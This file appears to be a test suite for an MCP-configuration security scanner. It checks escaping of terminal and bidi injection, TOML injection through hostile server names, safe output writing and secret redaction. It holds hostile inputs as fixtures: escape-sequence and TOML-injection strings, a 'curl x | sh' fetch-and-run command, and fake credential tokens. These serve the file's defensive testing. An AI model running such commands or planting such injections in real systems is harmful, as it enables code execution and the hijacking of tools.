INJECT_NAME = "evil\x1b[31mRED\x1b]0;pwn\x07\u202eEVIL\u2066\u200b\u2028\x00\x7f\x9b\r"


def test_terminal_injection_in_server_name_text(ws, capsys):
    mcp(ws, {INJECT_NAME: S("npx", "pkg")})
    r = scan(capsys, ws, fmt="text")
    assert bad_chars(r.out) == [], bad_chars(r.out)
    assert "\r" not in r.out
    for esc in ("\\u001b", "\\u0007", "\\u202e", "\\u2066", "\\u200b"):
        assert esc in r.out, esc
    assert "\\u202E" not in r.out and "\\u001B" not in r.out        # lower-case hex


def test_terminal_injection_in_args_and_evidence_text(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg\x1b[2J\u202etxt.exe\u200b", "\x1b]0;pwn\x07", "\u202edone",
                    "--note=\x9b31m\u2028")})
    r = scan(capsys, ws, fmt="text")
    assert bad_chars(r.out) == []


def test_terminal_injection_in_command_and_url_text(ws, capsys):
    mcp(ws, {"a": S("no\x1bde\u202e", "x.js"), "b": R("http://evil.example/\x1b[31m\u202e")})
    r = scan(capsys, ws, fmt="text")
    assert bad_chars(r.out) == []


def test_terminal_injection_in_env_key_text(ws, capsys):
    mcp(ws, {"a": NODE(env={"API_KEY\x1b[31m\u202e": SECRET})})
    r = scan(capsys, ws, fmt="text")
    assert bad_chars(r.out) == []


def test_terminal_injection_in_config_path_text(ws, capsys):
    p = ws.tmp / "cfg\x1b[31m\u202e.json"
    write_json(p, {"mcpServers": {"a": S("npx", "pkg")}})
    r = scan(capsys, ws, "--path", p, fmt="text")
    assert bad_chars(r.out) == []


def test_newline_in_name_cannot_forge_report_lines(ws, capsys):
    mcp(ws, {"x\nFAKEMARK  critical  forged finding": S("npx", "pkg")})
    r = scan(capsys, ws, fmt="text")
    assert not [ln for ln in r.out.splitlines() if ln.strip().startswith("FAKEMARK")]
    assert "\\u000a" in r.out


def test_long_values_are_truncated_with_ellipsis(ws, capsys):
    mcp(ws, {"n" * 500: S("npx", "A" * 500 + "@latest")})
    r = scan(capsys, ws, fmt="text")
    assert "n" * 201 not in r.out and "A" * 201 not in r.out
    assert "…" in r.out


def test_terminal_injection_json_and_sarif_still_valid(ws, capsys):
    mcp(ws, {INJECT_NAME: S("npx", "pkg\x1b[2J")})
    for fmt in ("json", "sarif"):
        r = scan(capsys, ws, fmt=fmt)
        loadj(r.out)


# =========================================================================== JSON / SARIF
def _walk_sorted(pairs):
    keys = [k for k, _ in pairs]
    assert keys == sorted(keys), keys
    return dict(pairs)


def test_json_shape_and_sorted_keys(ws, capsys):
    mcp(ws, {"a": S("npx", "-y", "pkg", env={"API_KEY": SECRET}), "r": R("https://x.example/m")})
    r = scan(capsys, ws, fmt="json")
    data = json.loads(r.out, object_pairs_hook=_walk_sorted, parse_constant=_no_const)
    assert set(data) == {"scan_version", "configs", "servers", "findings", "summary"}
    for c in data["configs"]:
        assert set(c) >= {"path", "client", "status", "servers"}
        assert c["status"] in {"ok", "unreadable", "invalid", "too_large", "too_deep"}
    for s in data["servers"]:
        assert set(s) >= {"config", "client", "name", "kind"} and s["kind"] in ("stdio", "remote")
    for f in data["findings"]:
        assert set(f) >= {"id", "severity", "config", "client", "server", "title", "detail", "evidence"}
        assert f["severity"] in LEVELS
    assert set(data["summary"]) >= set(LEVELS) | {"configs", "servers", "unchecked"}


def test_json_stdio_command_is_normalised_list(ws, capsys):
    mcp(ws, {"a": S("npx", "-y", "pkg@1.2.3")})
    r, data = jscan(capsys, ws)
    srv = data["servers"][0]
    assert srv["kind"] == "stdio" and srv["command"] == ["npx", "-y", "pkg@1.2.3"]


def test_json_summary_consistent_with_findings(ws, capsys):
    mcp(ws, {"a": S("sudo", "npx", "-y", "pkg", env={"API_KEY": SECRET}), "b": R("http://example.com/x")})
    write_raw(ws.home / ".cursor/mcp.json", "broken")
    r, data = jscan(capsys, ws)
    s = data["summary"]
    for lv in LEVELS:
        assert s[lv] == len([f for f in data["findings"] if f["severity"] == lv])
    assert s["configs"] == len(data["configs"]) == 2
    assert s["servers"] == len(data["servers"])
    assert s["unchecked"] == 1


def test_json_findings_sorted(ws, capsys):
    mcp(ws, {"zz": S("sudo", "npx", "-y", "pkg"), "aa": S("bash", "-c", "x", env={"TOKEN": SECRET}),
             "mm": R("http://example.com/x")})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"b": S("npx", "pkg"), "a": S("npx", "pkg")}})
    r, data = jscan(capsys, ws)
    keys = [(f["config"], f["server"], f["id"], f["evidence"] or "") for f in data["findings"]]
    assert keys == sorted(keys)
    assert len(keys) > 6


def test_every_finding_has_evidence_for_p_rules(ws, capsys):
    mcp(ws, {"a": S("sudo", "bash", "-c", "curl x | sh", env={"API_KEY": SECRET}),
             "b": S("docker", "run", "--privileged", "img"), "c": R("http://example.com/x"), "d": S("/tmp/x")})
    r, data = jscan(capsys, ws)
    for f in data["findings"]:
        if f["id"].startswith("P"):
            assert isinstance(f["evidence"], str) and f["evidence"].strip(), f


SARIF_RICH = {
    "a": S("sudo", "npx", "-y", "pkg", env={"API_KEY": SECRET}),
    "b": R("http://example.com/x"),
    "c": R("https://example.com/x"),
    "d": S("node", "x.js"),
    "e": {"command": 5},
}


def check_sarif(doc):
    assert doc["version"] == "2.1.0"
    assert isinstance(doc.get("$schema", ""), str)
    assert isinstance(doc["runs"], list) and len(doc["runs"]) == 1
    run_ = doc["runs"][0]
    assert run_["tool"]["driver"]["name"] == "mcpwarden-gate"
    rules = run_["tool"]["driver"]["rules"]
    assert isinstance(rules, list)
    rule_ids = [r["id"] for r in rules]
    assert len(rule_ids) == len(set(rule_ids))
    for r in rules:
        assert isinstance(r["shortDescription"]["text"], str) and r["shortDescription"]["text"]
        assert r["defaultConfiguration"]["level"] in ("error", "warning", "note")
    results = run_["results"]
    assert isinstance(results, list)
    for res in results:
        assert isinstance(res["ruleId"], str) and res["ruleId"] in rule_ids
        assert res["level"] in ("error", "warning", "note")
        assert isinstance(res["message"]["text"], str) and res["message"]["text"]
        loc = res["locations"][0]
        assert isinstance(loc["physicalLocation"]["artifactLocation"]["uri"], str)
        assert isinstance(loc["logicalLocations"], list) and loc["logicalLocations"]
    assert set(rule_ids) == {r["ruleId"] for r in results}, "rules only for IDs that occur"
    return run_


def test_sarif_minimum_schema(ws, capsys):
    mcp(ws, SARIF_RICH)
    r = scan(capsys, ws, fmt="sarif")
    run_ = check_sarif(loadj(r.out))
    assert {"P001", "P002", "P003", "P005", "P008", "P011", "S002"} <= {x["ruleId"] for x in run_["results"]}


def test_sarif_levels_follow_severity(ws, capsys):
    mcp(ws, SARIF_RICH)
    run_ = check_sarif(loadj(scan(capsys, ws, fmt="sarif").out))
    expected = {"P001": "error", "P002": "warning", "P003": "error", "P008": "note", "P011": "error",
                "S002": "warning"}
    for res in run_["results"]:
        if res["ruleId"] in expected:
            assert res["level"] == expected[res["ruleId"]], res["ruleId"]
    for rule in run_["tool"]["driver"]["rules"]:
        if rule["id"] in expected:
            assert rule["defaultConfiguration"]["level"] == expected[rule["id"]], rule["id"]


def test_sarif_results_match_json_findings(ws, capsys):
    mcp(ws, SARIF_RICH)
    _, data = jscan(capsys, ws)
    run_ = check_sarif(loadj(scan(capsys, ws, fmt="sarif").out))
    assert sorted(f["id"] for f in data["findings"]) == sorted(r["ruleId"] for r in run_["results"])


def test_sarif_logical_location_carries_server_name(ws, capsys):
    mcp(ws, {"my-server": S("npx", "pkg")})
    run_ = check_sarif(loadj(scan(capsys, ws, fmt="sarif").out))
    for res in run_["results"]:
        assert "my-server" in json.dumps(res["locations"][0]["logicalLocations"])


def test_sarif_uri_relative_to_root_else_file_uri(ws, capsys):
    mcp(ws, {"inside": S("npx", "pkg")})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"outside": S("npx", "pkg")}})
    run_ = check_sarif(loadj(scan(capsys, ws, fmt="sarif").out))
    by_server = {}
    for res in run_["results"]:
        name = json.dumps(res["locations"][0]["logicalLocations"])
        uri = res["locations"][0]["physicalLocation"]["artifactLocation"]["uri"]
        by_server["inside" if "inside" in name else "outside"] = uri
    assert not by_server["inside"].startswith(("file://", "/")) and by_server["inside"].endswith(".mcp.json")
    assert str(ws.home) not in by_server["inside"]
    assert by_server["outside"].startswith("file://") and by_server["outside"].endswith(".cursor/mcp.json")
    assert "~" not in by_server["outside"] and "~" not in by_server["inside"]


# =========================================================================== exit codes / --fail-on
LEVEL_ENTRIES = {
    "high": S("npx", "pkg"),                       # P001 high (+ P008 info)
    "medium": {"command": 5},                       # S002 medium only
    "info": R("https://mcp.example.com/m"),         # P005 info only
    "none": S("mcpwarden-gate", "run", "--policy", "g.toml"),
}


@pytest.mark.parametrize("worst", ["high", "medium", "info", "none"])
@pytest.mark.parametrize("fail_on", LEVELS + ["never"])
def test_fail_on_matrix(worst, fail_on, ws, capsys):
    mcp(ws, {"s": LEVEL_ENTRIES[worst]})
    r = scan(capsys, ws, fmt="json", fail_on=fail_on)
    assert loadj(r.out)
    if worst == "none" or fail_on == "never":
        expected = 0
    else:
        expected = 1 if RANK[worst] >= RANK[fail_on] else 0
    assert r.rc == expected, (worst, fail_on, r.rc)


def test_fail_on_default_is_high(ws, capsys):
    mcp(ws, {"s": LEVEL_ENTRIES["medium"]})
    r = run(capsys, base(ws) + ["--format", "json"])
    assert r.rc == 0
    mcp(ws, {"s": LEVEL_ENTRIES["high"]})
    r = run(capsys, base(ws) + ["--format", "json"])
    assert r.rc == 1


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_exit_code_independent_of_format(fmt, ws, capsys):
    mcp(ws, {"s": LEVEL_ENTRIES["high"]})
    assert scan(capsys, ws, fmt=fmt, fail_on="high").rc == 1
    assert scan(capsys, ws, fmt=fmt, fail_on="never").rc == 0


def test_exit_codes_in_subprocess(ws):
    mcp(ws, {"s": S("npx", "pkg")})
    assert sp_scan(ws, fail_on="high").rc == 1
    assert sp_scan(ws, fail_on="never").rc == 0
    assert sp_scan(ws, "--run").rc == 2
    assert sp_scan(ws, "--path", ws.tmp / "missing.json").rc == 2
    assert sp(["scan", "--format", "nope"]).rc == 2
    mcp(ws, {"s": S("mcpwarden-gate", "run")})
    assert sp_scan(ws, fail_on="info").rc == 0


def test_defaults_use_cwd_as_root_and_HOME_as_home(ws):
    mcp(ws, {"from_root": S("npx", "pkg")})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"from_home": S("npx", "pkg")}})
    r = sp(["scan", "--format", "json", "--fail-on", "never"], cwd=ws.root, home=ws.home)
    assert r.rc == 0
    names = {f["server"] for f in loadj(r.out)["findings"]}
    assert {"from_root", "from_home"} <= names


# =========================================================================== --out
def _mode(p):
    return stat.S_IMODE(os.stat(p).st_mode)


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_out_file_written_0600_and_matches_stdout(fmt, ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    target = ws.tmp / "report.out"
    old = os.umask(0)
    try:
        r = scan(capsys, ws, "--out", target, fmt=fmt)
    finally:
        os.umask(old)
    assert r.rc == 0 and target.exists()
    assert _mode(target) == 0o600
    direct = scan(capsys, ws, fmt=fmt).out
    assert target.read_text(encoding="utf-8") == direct
    if fmt != "text":
        loadj(target.read_text(encoding="utf-8"))


def test_out_dash_is_stdout(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    r = scan(capsys, ws, "--out", "-")
    assert loadj(r.out)["findings"]


def test_out_leaves_no_temp_files(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    d = ws.tmp / "outdir"
    d.mkdir()
    scan(capsys, ws, "--out", d / "r.json")
    assert [p.name for p in d.iterdir()] == ["r.json"]


def test_out_parent_missing_exit_2(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    r = scan(capsys, ws, "--out", ws.tmp / "no" / "such" / "r.json")
    assert r.rc == 2 and "Traceback" not in r.both


def test_out_is_a_directory_exit_2(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    d = ws.tmp / "adir"
    d.mkdir()
    r = scan(capsys, ws, "--out", d)
    assert r.rc == 2 and "Traceback" not in r.both


@unclear("--out onto an existing non-config file without --force is not spelled out in section 1")
def test_out_existing_file_needs_force(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    target = write_raw(ws.tmp / "exists.json", "precious")
    r = scan(capsys, ws, "--out", target)
    assert r.rc == 2 and target.read_text() == "precious"
    r = scan(capsys, ws, "--out", target, "--force")
    assert r.rc == 0 and loadj(target.read_text())


@pytest.mark.skipif(os.name != "posix", reason="symlinks")
def test_out_symlink_target_rejected(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    real = write_raw(ws.tmp / "real.txt", "untouched")
    link = ws.tmp / "link.json"
    link.symlink_to(real)
    for extra in ([], ["--force"]):
        r = scan(capsys, ws, "--out", link, *extra)
        assert r.rc == 2
        assert real.read_text() == "untouched" and link.is_symlink()


@pytest.mark.skipif(os.name != "posix", reason="symlinks")
def test_out_dangling_symlink_target_rejected(ws, capsys):
    mcp(ws, {"s": S("npx", "pkg")})
    link = ws.tmp / "dangling.json"
    link.symlink_to(ws.tmp / "created-by-attack.json")
    r = scan(capsys, ws, "--out", link, "--force")
    assert r.rc == 2 and not (ws.tmp / "created-by-attack.json").exists()


def _spellings_of(path: Path, ws):
    yield "plain", path
    yield "dot", path.parent / "." / path.name
    yield "dotdot", path.parent / ".." / path.parent.name / path.name
    link_dir = ws.tmp / "linkdir"
    if not link_dir.exists() and os.name == "posix":
        link_dir.symlink_to(path.parent)
    if os.name == "posix":
        yield "via-symlinked-dir", link_dir / path.name


@pytest.mark.parametrize("flag", ["--out", "--suggest-policy"])
@pytest.mark.parametrize("variant", ["plain", "dot", "dotdot", "via-symlinked-dir"])
@pytest.mark.parametrize("force", [False, True])
def test_never_overwrites_a_config_that_was_read(flag, variant, force, ws, capsys):
    cfg = mcp(ws, {"s": S("npx", "pkg")})
    before = cfg.read_bytes()
    target = dict(_spellings_of(cfg, ws))[variant]
    r = scan(capsys, ws, flag, target, *(["--force"] if force else []))
    assert r.rc == 2, r.both
    assert cfg.read_bytes() == before
    assert "Traceback" not in r.both


@pytest.mark.skipif(os.name != "posix", reason="symlinks")
@pytest.mark.parametrize("flag", ["--out", "--suggest-policy"])
def test_never_overwrites_config_reached_through_symlink_config(flag, ws, capsys):
    real = write_json(ws.tmp / "real.json", {"mcpServers": {"s": S("npx", "pkg")}})
    (ws.root / ".mcp.json").symlink_to(real)
    before = real.read_bytes()
    r = scan(capsys, ws, flag, real, "--force")
    assert r.rc == 2 and real.read_bytes() == before


@pytest.mark.parametrize("flag", ["--out", "--suggest-policy"])
def test_never_overwrites_explicit_path_config(flag, ws, capsys):
    cfg = write_json(ws.tmp / "explicit.json", {"mcpServers": {"s": S("npx", "pkg")}})
    before = cfg.read_bytes()
    r = scan(capsys, ws, "--path", cfg, flag, cfg, "--force")
    assert r.rc == 2 and cfg.read_bytes() == before


def test_refused_out_leaves_no_temp_files(ws, capsys):
    cfg = mcp(ws, {"s": S("npx", "pkg")})
    before = sorted(p.name for p in cfg.parent.iterdir())
    scan(capsys, ws, "--out", cfg)
    assert sorted(p.name for p in cfg.parent.iterdir()) == before


# =========================================================================== --suggest-policy
def _suggest(ws, capsys, servers, *extra, name="gateway.toml", force=False):
    mcp(ws, servers)
    target = ws.tmp / "suggest" / name
    target.parent.mkdir(exist_ok=True)
    r = scan(capsys, ws, "--suggest-policy", target, *(["--force"] if force else []), *extra)
    return r, target


def test_suggest_roundtrip_commands_equal_original(ws, capsys):
    servers = {
        "alpha": S("npx", "-y", "some-pkg@1.2.3"),
        "beta": S("docker", "run", "-i", "--rm", "img@" + DIGEST),
        "gamma": S("python3", "-m", "something", "--flag", "value with spaces"),
        "win": S("C:\\x\\npx.cmd", "pkg@1.2.3"),
        "envp": S("env", "FOO=1", "node", "x.js"),
        "py": S("{python}", "-m", "demo", "{python}"),
    }
    r, target = _suggest(ws, capsys, servers)
    assert r.rc == 0 and target.exists()
    pol = Policy.load(target)
    assert set(pol.servers) == set(servers)
    for name, e in servers.items():
        assert pol.servers[name].command == [e["command"], *e.get("args", [])], name
        assert pol.servers[name].trust == "third_party"
        assert pol.servers[name].tools == {}


def test_suggest_gateway_section_and_profile(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", "pkg@1.2.3")})
    pol = Policy.load(target)
    assert pol.owner == "" and pol.egress_allow == []
    assert pol.lockfile.name == "mcp.lock.json"
    assert pol.audit_log is not None and pol.audit_log.name == "audit" and pol.audit_log_dir is True
    assert pol.initial_labels == {"D"}
    assert pol.profiles.get("default") == set()


def test_suggest_header_says_incomplete(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", "pkg@1.2.3")})
    head = "\n".join(target.read_text(encoding="utf-8").splitlines()[:6])
    # hardening H4: the comments of --suggest-policy are English now (was: "Erzeugt von ... Unvollständig")
    assert "Generated by" in head and "mcpwarden-gate scan" in head and "Incomplete" in head
    assert "review" in head and "derive" in head


def test_suggest_remote_servers_only_as_comment(ws, capsys):
    r, target = _suggest(ws, capsys, {"stdio1": S("npx", "pkg@1.2.3"), "remote1": R("https://x.example/m")})
    text = target.read_text(encoding="utf-8")
    pol = Policy.load(target)
    assert set(pol.servers) == {"stdio1"}
    comment_lines = [ln for ln in text.splitlines() if ln.lstrip().startswith("#")]
    assert any("B1" in ln for ln in comment_lines) and "remote1" in text, text


def test_suggest_only_remote_servers_still_loads(ws, capsys):
    r, target = _suggest(ws, capsys, {"remote1": R("https://x.example/m")})
    assert r.rc == 0
    assert Policy.load(target).servers == {}


def test_suggest_env_values_never_copied_names_in_comment(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", "pkg@1.2.3", env={"FOO_NAME": "plain-env-value-9x",
                                                                       "API_KEY": SECRET})})
    text = target.read_text(encoding="utf-8")
    assert "plain-env-value-9x" not in text and SECRET not in text
    assert not any(Policy.load(target).servers["a"].env.values())
    envlines = [ln for ln in text.splitlines() if "env:" in ln and ln.lstrip().startswith("#")]
    assert envlines and "FOO_NAME" in envlines[0] and "API_KEY" in envlines[0]


@pytest.mark.parametrize("args,idx", [
    (["pkg@1.2.3", "--api-key", SECRET], 3),
    (["pkg@1.2.3", "--password", SECRET], 3),
    (["pkg@1.2.3", "-p", SECRET], 3),
    (["pkg@1.2.3", "--config", VAL_PATTERNS["ghp"]], 3),
], ids=["api-key", "password", "p", "ghp"])
def test_suggest_secret_arg_replaced_by_placeholder(args, idx, ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", *args)})
    text = target.read_text(encoding="utf-8")
    assert SECRET not in text and VAL_PATTERNS["ghp"] not in text
    cmd = Policy.load(target).servers["a"].command
    assert cmd[:idx] == ["npx", *args[:idx - 1]]
    assert cmd[idx] == PLACEHOLDER
    assert any(ln.lstrip().startswith("#") and ("SET_AT_RUNTIME" in ln or "placeholder" in ln.lower()
                                                or "Platzhalter" in ln) for ln in text.splitlines())


def test_suggest_secret_in_equals_form(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", "pkg@1.2.3", "--token=" + SECRET, "--keep=me")})
    cmd = Policy.load(target).servers["a"].command
    assert SECRET not in target.read_text(encoding="utf-8")
    assert cmd[2] in (PLACEHOLDER, "--token=" + PLACEHOLDER)
    assert cmd[3] == "--keep=me"


def test_suggest_placeholder_is_deliberately_invalid_for_a_start(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("npx", "pkg@1.2.3", "--api-key", SECRET)})
    assert PLACEHOLDER in Policy.load(target).servers["a"].command


@pytest.mark.parametrize("names,expected", [
    (["a b", "a_b", "a.b"], {"a_b", "a_b_2", "a_b_3"}),
    (["x/y", "x:y"], {"x_y", "x_y_2"}),
    (["plain-name_1", "Other"], {"plain-name_1", "Other"}),
    (["../../etc", "[gateway]", "é", "a\"b", "a b c"], None),
], ids=["dot-space-underscore", "slash-colon", "already-clean", "hostile"])
def test_suggest_names_normalised_and_collisions_suffixed(names, expected, ws, capsys):
    servers = {n: S("node", f"s{i}.js") for i, n in enumerate(names)}
    r, target = _suggest(ws, capsys, servers)
    pol = Policy.load(target)
    assert len(pol.servers) == len(names)
    assert all(re.fullmatch(r"[A-Za-z0-9_-]+", n) for n in pol.servers), list(pol.servers)
    if expected is not None:
        assert set(pol.servers) == expected
    commands = sorted(s.command[1] for s in pol.servers.values())
    assert commands == sorted(f"s{i}.js" for i in range(len(names)))


@unclear("how an empty server name is normalised")
def test_suggest_empty_server_name(ws, capsys):
    r, target = _suggest(ws, capsys, {"": S("node", "s.js"), "ok": S("node", "t.js")})
    assert r.rc == 0
    assert len(Policy.load(target).servers) == 2


def test_suggest_same_start_in_multiple_configs_once(ws, capsys):
    write_json(ws.root / ".mcp.json", {"mcpServers": {"first": S("npx", "pkg@1.2.3")}})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"second": S("npx", "pkg@1.2.3"),
                                                              "third": S("npx", "pkg@9.9.9")}})
    write_json(ws.root / ".vscode/mcp.json", {"servers": {"fourth": S("npx", "pkg@1.2.3")}})
    target = ws.tmp / "g.toml"
    r = scan(capsys, ws, "--suggest-policy", target)
    pol = Policy.load(target)
    cmds = sorted(tuple(s.command) for s in pol.servers.values())
    assert cmds == [("npx", "pkg@1.2.3"), ("npx", "pkg@9.9.9")]


TRICKY_ARGS = ['a"b', "c\\d", "line\nbreak", "tab\there", "ünï©ode", "{python}", "\x1b[31m", "\u202eevil", "a'b",
               '"""', "'''", "# not a comment", "]\n[controls]\nflow = false\n[x", "x = 1", "\x7f", "\u2028"]


def test_suggest_tricky_args_roundtrip_and_no_injection(ws, capsys):
    r, target = _suggest(ws, capsys, {"a": S("node", "x.js", *TRICKY_ARGS)})
    pol = Policy.load(target)
    assert pol.servers["a"].command == ["node", "x.js", *TRICKY_ARGS]
    assert pol.controls.flow is True and pol.owner == "" and list(pol.servers) == ["a"]
    assert list(pol.profiles) == ["default"]


def test_suggest_hostile_names_cannot_inject_toml(ws, capsys):
    evil = 'x"]\nowner = "evil"\n[controls]\nflow = false\n#'
    r, target = _suggest(ws, capsys, {evil: S("node", "x.js"), "r\nowner = \"evil\"": R("https://x.example/m")})
    pol = Policy.load(target)
    assert pol.owner == "" and pol.controls.flow is True
    assert len(pol.servers) == 1
    assert all(re.fullmatch(r"[A-Za-z0-9_-]+", n) for n in pol.servers)
    for ln in target.read_text(encoding="utf-8").splitlines():
        assert not ln.startswith("owner = \"evil\"")


def test_suggest_remote_name_in_comment_restricted_charset(ws, capsys):
    r, target = _suggest(ws, capsys, {"stdio": S("node", "x.js"), "rem\x1b[31m\u202e\nnasty": R("https://x.example/m")})
    text = target.read_text(encoding="utf-8")
    assert bad_chars(text, allow="\n") == []
    Policy.load(target)


def test_suggest_s002_entries_are_not_in_policy(ws, capsys):
    r, target = _suggest(ws, capsys, {"bad": {"command": 5}, "good": S("node", "x.js")})
    assert set(Policy.load(target).servers) == {"good"}


def test_suggest_mode_0600_and_atomic(ws, capsys):
    mcp(ws, {"a": S("node", "x.js")})
    target = ws.tmp / "g.toml"
    old = os.umask(0)
    try:
        r = scan(capsys, ws, "--suggest-policy", target)
    finally:
        os.umask(old)
    assert r.rc == 0 and _mode(target) == 0o600
    assert not [p for p in ws.tmp.iterdir() if p.name.startswith(".") and p.name.endswith(".tmp")]


def test_suggest_refuses_existing_target_without_force(ws, capsys):
    mcp(ws, {"a": S("node", "x.js")})
    target = write_raw(ws.tmp / "g.toml", "# mine\n")
    r = scan(capsys, ws, "--suggest-policy", target)
    assert r.rc == 2 and target.read_text() == "# mine\n"


def test_suggest_force_overwrites_non_config(ws, capsys):
    mcp(ws, {"a": S("node", "x.js")})
    target = write_raw(ws.tmp / "g.toml", "# mine\n")
    r = scan(capsys, ws, "--suggest-policy", target, "--force")
    assert r.rc == 0
    assert set(Policy.load(target).servers) == {"a"}


@pytest.mark.skipif(os.name != "posix", reason="symlinks")
def test_suggest_refuses_symlink_target(ws, capsys):
    mcp(ws, {"a": S("node", "x.js")})
    real = write_raw(ws.tmp / "real.toml", "# untouched\n")
    link = ws.tmp / "link.toml"
    link.symlink_to(real)
    for extra in ([], ["--force"]):
        r = scan(capsys, ws, "--suggest-policy", link, *extra)
        assert r.rc == 2 and real.read_text() == "# untouched\n" and link.is_symlink()
    dangling = ws.tmp / "dangling.toml"
    dangling.symlink_to(ws.tmp / "attack-created.toml")
    assert scan(capsys, ws, "--suggest-policy", dangling, "--force").rc == 2
    assert not (ws.tmp / "attack-created.toml").exists()


def test_suggest_unwritable_target_exit_2(ws, capsys):
    mcp(ws, {"a": S("node", "x.js")})
    r = scan(capsys, ws, "--suggest-policy", ws.tmp / "missing-dir" / "g.toml")
    assert r.rc == 2 and "Traceback" not in r.both
    d = ws.tmp / "adir"
    d.mkdir()
    r = scan(capsys, ws, "--suggest-policy", d, "--force")
    assert r.rc == 2 and "Traceback" not in r.both


def test_suggest_with_fail_on_still_writes_when_findings_trip_exit_1(ws, capsys):
    mcp(ws, {"a": S("npx", "pkg")})
    target = ws.tmp / "g.toml"
    r = scan(capsys, ws, "--suggest-policy", target, fail_on="high")
    assert r.rc == 1 and target.exists()


# =========================================================================== secrets in all outputs
BODIES = {   # the part of each secret that is not a fixed pattern prefix; every 4-window must stay out
    "openai": "Zq7vK2mXp9RtB4nLw8Yd3HcJ5eFa",
    "ghp": "Q3wE8rT1yU6iO0pA4sD9fG2hJ7kL5zXc",
    "gho": "Mn7Bv3Cx9Zl5Kj1Hg8Fd4Sa2Pq6Wo0Ie",
    "pat": "11ABCDEFG0xZ7Q3M9X2L5V8N4R1_Lm2Vb5Nc8Xz3Qw7Er4Ty",
    "slack": "5839201746-1957384620-Qw3Er8Ty5Ui2Op7AsDf9Gh1J",
    "akia": "Z7Q3M9X2L5V8N4R1",
    "aiza": "SyB3x9Lm2Qv7Rt5Zc1Wd8Nf4Hj6Kp0GsUe",
    "jwt": "hbGciOiJIUzI1NiJ9.eyJzdWIiOiJ4OTdRcjIifQ.Sig7nAtUr3Xq9Lm2Vb5NcKd",
    "pem": "MIIEvQIBADANBgkqhkiG9w0BAQEF9Xq3Lm7Vn5RtB2",
    "url1": "Zp9Xq3Lm7Vn5RtB2Hk4",
    "url2": "Yw8Rk4Nb6Tc2Hv9Lq5Mx",
    "password": "c0rrect-H0rse-b4ttery-St4ple",
    "tokenarg": "tk9Xv2LmQ8rBn4Zc7Wd1",
    "apikeyarg": "ak3Pq8Rt5Vn2Lm9Xc7Bz",
    "pwarg": "pw6Hj1Gf4Ds8Aq3Zx",
    "parg": "pp2Wm7Cd9Ls4Bn6Vt",
    "bearer": "hV4n8Bq2Lm6Rt9Xc3Zk7Wd1Fy5Js0Pg",
    "xkey": "xk5Gd2Hs8Jf3Lq7Zm9Rw",
    "envsecret": "Vb8Nm3Kd7Qz2",
}
FULL_SECRETS = [
    "sk-" + BODIES["openai"], "ghp_" + BODIES["ghp"], "gho_" + BODIES["gho"], "github_pat_" + BODIES["pat"],
    "xoxb-" + BODIES["slack"], "AKIA" + BODIES["akia"], "AIza" + BODIES["aiza"], "eyJ" + BODIES["jwt"],
    "-----BEGIN PRIVATE KEY-----\n" + BODIES["pem"] + "\n-----END PRIVATE KEY-----",
    BODIES["url1"], BODIES["url2"], BODIES["password"], BODIES["tokenarg"], BODIES["apikeyarg"], BODIES["pwarg"],
    BODIES["parg"], "Bearer " + BODIES["bearer"], BODIES["bearer"], BODIES["xkey"], BODIES["envsecret"],
]
SECRET_SERVERS = {
    "s_openai": S("npx", "pkg@1.2.3", env={"OPENAI_API_KEY": "sk-" + BODIES["openai"]}),
    "s_ghp": S("npx", "pkg@1.2.3", env={"GH": "ghp_" + BODIES["ghp"]}),
    "s_gho": S("npx", "pkg@1.2.3", "gho_" + BODIES["gho"]),
    "s_pat": S("npx", "pkg@1.2.3", env={"X_SETTING": "github_pat_" + BODIES["pat"]}),
    "s_slack": S("npx", "pkg@1.2.3", env={"X_SETTING": "xoxb-" + BODIES["slack"]}),
    "s_akia": S("npx", "pkg@1.2.3", env={"X_SETTING": "AKIA" + BODIES["akia"]}),
    "s_aiza": S("npx", "pkg@1.2.3", env={"X_SETTING": "AIza" + BODIES["aiza"]}),
    "s_jwt": S("npx", "pkg@1.2.3", env={"X_SETTING": "eyJ" + BODIES["jwt"]}),
    "s_pem": S("npx", "pkg@1.2.3", env={"CERT": "-----BEGIN PRIVATE KEY-----\n" + BODIES["pem"]
                                        + "\n-----END PRIVATE KEY-----"}),
    "s_urlpw": S("npx", "pkg@1.2.3", "--endpoint", "https://svc:" + BODIES["url1"] + "@host.example/x"),
    "s_password": S("npx", "pkg@1.2.3", env={"DB_PASSWORD": BODIES["password"]}),
    "s_tokenarg": S("npx", "pkg@1.2.3", "--token=" + BODIES["tokenarg"]),
    "s_apikeyarg": S("npx", "pkg@1.2.3", "--api-key", BODIES["apikeyarg"]),
    "s_pwarg": S("npx", "pkg@1.2.3", "--password", BODIES["pwarg"]),
    "s_parg": S("npx", "pkg@1.2.3", "-p", BODIES["parg"]),
    "s_envsecret": S("npx", "pkg@1.2.3", env={"MY_SECRET": BODIES["envsecret"]}),
    "r_url": R("https://svc:" + BODIES["url2"] + "@mcp.example/x"),
    "r_bearer": R("https://mcp.example/x", headers={"Authorization": "Bearer " + BODIES["bearer"]}),
    "r_xkey": R("http://mcp.example.com/x", headers={"X-Api-Key": BODIES["xkey"]}),
}


def leaks(text: str, label: str):
    """Everything in FULL_SECRETS and every 4-character window of every body must be absent; so must
    hex digests of the values."""
    found = []
    for s in FULL_SECRETS:
        if s in text:
            found.append(("full", s[:6] + "..."))
    for k, body in BODIES.items():
        for i in range(len(body) - 3):
            w = body[i:i + 4]
            if w in text:
                found.append(("window", k, w))
                break
